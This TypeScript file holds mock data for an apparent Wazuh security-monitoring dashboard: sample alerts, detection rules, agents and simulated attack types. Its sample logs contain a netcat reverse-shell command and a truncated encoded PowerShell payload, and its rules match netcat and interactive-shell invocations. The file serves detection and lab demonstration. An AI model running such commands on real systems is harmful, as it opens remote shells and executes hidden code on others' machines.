import { Alert, Agent, AttackType } from "./types";

export const mockAlerts: Alert[] = [
  {
    id: "alert-1",
    timestamp: "2026-07-01T01:10:00Z",
    ruleId: "100002",
    description: "Enterprise: High frequency SSH brute-force attack detected.",
    severity: 10,
    agent: "ubuntu-server",
    srcIp: "185.122.45.67",
    dstIp: "192.168.10.15",
    mitreTactics: "Credential Access (T1110.001)",
    category: "Authentication",
    details: "Failed logins count: 42 within 120 seconds. Automated drop-rule invoked via Active Response.",
    ruleXml: `<rule id="100002" level="10" frequency="5" timeframe="120">
    <if_matched_sid>100001</if_matched_sid>
    <same_source_ip />
    <description>Enterprise: High frequency SSH brute-force attack detected.</description>
    <mitre><id>T1110.001</id></mitre>
</rule>`,
    rawLog: "Jul 01 01:09:44 ubuntu-server sshd[384210]: Failed password for invalid user root from 185.122.45.67 port 59124 ssh2"
  },
  {
    id: "alert-2",
    timestamp: "2026-07-01T01:14:15Z",
    ruleId: "100101",
    description: "Enterprise: Highly suspicious encoded PowerShell command line detected.",
    severity: 12,
    agent: "windows-workstation",
    srcIp: "192.168.10.22",
    dstIp: "10.0.0.1",
    mitreTactics: "Execution (T1059.001), Defense Evasion (T1027.002)",
    category: "PowerShell Abuse",
    details: "Detected base64-encoded string parameter passed to powershell.exe during runtime.",
    ruleXml: `<rule id="100101" level="12">
    <if_matched_sid>100100</if_matched_sid>
    <field name="win.eventdata.commandLine">-e\\s|-enc\\s|-encodedcommand\\s</field>
    <description>Enterprise: Highly suspicious encoded PowerShell command line detected.</description>
</rule>`,
    rawLog: "EventID: 1\nImage: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\nCommandLine: powershell.exe -NoProfile -ExecutionPolicy Bypass -encodedcommand JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADEAMAAuADUAMAAiACwANAA0ADQANAUp..."
  },
  {
    id: "alert-3",
    timestamp: "2026-07-01T01:22:40Z",
    ruleId: "100800",
    description: "Enterprise: VirusTotal Threat Detection - Active malware hash identified on host!",
    severity: 14,
    agent: "windows-workstation",
    srcIp: "192.168.10.22",
    dstIp: "N/A",
    mitreTactics: "Execution (T1204.002)",
    category: "Malware",
    details: "Integrity scanner triggered. File: 'C:\\Users\\Public\\Downloads\\invoice_pdf.exe'. MD5 hash matched threat signature on VirusTotal.",
    ruleXml: `<rule id="100800" level="14">
    <if_group>syscheck</if_group>
    <field name="virustotal.malicious">^([1-9]|[1-9][0-9])$</field>
    <description>Enterprise: VirusTotal Threat Detection - Active malware hash identified on host!</description>
</rule>`,
    rawLog: "syscheck FIM Alert: md5 changed from clean to 44d88612feab270d370716c056d65662 | VirusTotal: 58 detections found"
  },
  {
    id: "alert-4",
    timestamp: "2026-07-01T01:35:10Z",
    ruleId: "100200",
    description: "Enterprise: Active Interactive Reverse Shell command invocation detected!",
    severity: 13,
    agent: "ubuntu-server",
    srcIp: "192.168.10.15",
    dstIp: "10.0.0.55",
    mitreTactics: "Execution (T1059.004)",
    category: "Reverse Shell",
    details: "Interactive shell spawning detected via Netcat invocation mapping to standard console stream.",
    ruleXml: `<rule id="100200" level="13">
    <if_group>sysmon_event1</if_group>
    <field name="win.eventdata.commandLine">nc\\s|netcat\\s|bash\\s-i|sh\\s-i</field>
    <description>Enterprise: Active Interactive Reverse Shell command invocation detected!</description>
</rule>`,
    rawLog: "EventID: 1\nImage: /usr/bin/nc\nCommandLine: nc -nv 10.0.0.55 4444 -e /bin/sh"
  },
  {
    id: "alert-5",
    timestamp: "2026-07-01T01:42:00Z",
    ruleId: "100300",
    description: "Enterprise: Massive rapid file encryption/ransomware pattern detected (FIM)!",
    severity: 12,
    agent: "windows-workstation",
    srcIp: "192.168.10.22",
    dstIp: "N/A",
    mitreTactics: "Impact (T1486)",
    category: "Ransomware",
    details: "Wazuh FIM module recorded 14 modification events targeting Documents directories with custom locked extensions within 5 seconds.",
    ruleXml: `<rule id="100300" level="12" frequency="10" timeframe="20">
    <if_group>syscheck</if_group>
    <field name="path">\\.locked$|\\.encrypt$|\\.crypto$</field>
</rule>`,
    rawLog: "FIM syscheck alert: File created C:\\Users\\Public\\Documents\\financials.xlsx.locked | hash updated"
  },
  {
    id: "alert-6",
    timestamp: "2026-07-01T01:50:33Z",
    ruleId: "100500",
    description: "Enterprise: Unauthorized USB Storage Device connected to the endpoint.",
    severity: 7,
    agent: "windows-workstation",
    srcIp: "192.168.10.22",
    dstIp: "N/A",
    mitreTactics: "Initial Access (T1200)",
    category: "Hardware",
    details: "Registry configuration audit detected new driver load mapping to USBSTOR device profile.",
    ruleXml: `<rule id="100500" level="7">
    <if_sid>60100</if_sid>
    <match>USBSTOR|USB\\sMass\\sStorage</match>
    <description>Enterprise: Unauthorized USB Storage Device connected to the endpoint.</description>
</rule>`,
    rawLog: "Security Log EventID: 6416 | Device Category: USBSTOR | HardwareID: USB\\VID_058F&PID_6387"
  }
];

export const mockAgents: Agent[] = [
  {
    id: "ubuntu-server",
    name: "ubuntu-server",
    ip: "192.168.10.15",
    status: "active",
    os: "linux",
    lastKeepalive: "Just now",
    agentVersion: "Wazuh Agent v4.8.0",
    auditStatus: "enabled",
    fimStatus: "enabled",
    sysmonStatus: "not_applicable"
  },
  {
    id: "windows-workstation",
    name: "windows-workstation",
    ip: "192.168.10.22",
    status: "active",
    os: "windows",
    lastKeepalive: "2 min ago",
    agentVersion: "Wazuh Agent v4.8.0",
    auditStatus: "disabled",
    fimStatus: "enabled",
    sysmonStatus: "enabled"
  },
  {
    id: "kali-attacker",
    name: "kali-attacker-sim",
    ip: "192.168.10.99",
    status: "active",
    os: "kali",
    lastKeepalive: "Just now",
    agentVersion: "Unmanaged Node",
    auditStatus: "disabled",
    fimStatus: "disabled",
    sysmonStatus: "not_applicable"
  }
];

export const attackTypes: AttackType[] = [
  {
    id: "att-1",
    name: "SSH Password Brute Force",
    description: "Simulates high-velocity password guessing targeting SSH ports.",
    category: "Credential Access",
    mitreTechnique: "Brute Force",
    mitreId: "T1110.001",
    logsTriggered: "auth.log, Wazuh 100002"
  },
  {
    id: "att-2",
    name: "Encoded PowerShell Execution",
    description: "Simulates stealth payload execution utilizing base64 encoding filters.",
    category: "Execution",
    mitreTechnique: "Command and Scripting Interpreter",
    mitreId: "T1059.001",
    logsTriggered: "Microsoft-Windows-Sysmon/Operational, Wazuh 100101"
  },
  {
    id: "att-3",
    name: "EICAR Malware Signature Drop",
    description: "Drops an industry standard anti-virus test file to evaluate integrity configurations.",
    category: "Defense Evasion",
    mitreTechnique: "Indicator Removal on Host",
    mitreId: "T1027",
    logsTriggered: "Wazuh FIM syscheck, Wazuh 100800"
  },
  {
    id: "att-4",
    name: "Netcat Reverse Shell Trigger",
    description: "Executes standard reverse shell patterns utilizing open TCP listeners.",
    category: "Command & Control",
    mitreTechnique: "Non-Application Layer Protocol",
    mitreId: "T1095",
    logsTriggered: "Sysmon Network logs, Wazuh 100200"
  }
];
